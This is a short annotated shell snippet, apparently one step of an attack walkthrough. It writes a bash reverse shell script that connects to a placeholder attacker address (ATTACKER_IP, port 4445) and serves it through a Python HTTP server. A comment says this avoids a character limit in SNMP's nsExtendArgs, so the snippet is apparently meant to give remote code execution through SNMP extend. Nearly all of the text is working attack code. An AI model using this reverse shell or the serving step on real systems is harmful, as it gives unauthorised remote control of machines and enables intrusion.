# What it does: create and serve the reverse shell script via Python HTTP server.
# Why here: avoids the character limit in nsExtendArgs.
cat > shell.sh << 'EOF'
#!/bin/bash
/bin/bash -i >& /dev/tcp/ATTACKER_IP/4445 0>&1
EOF
python3 -m http.server 80
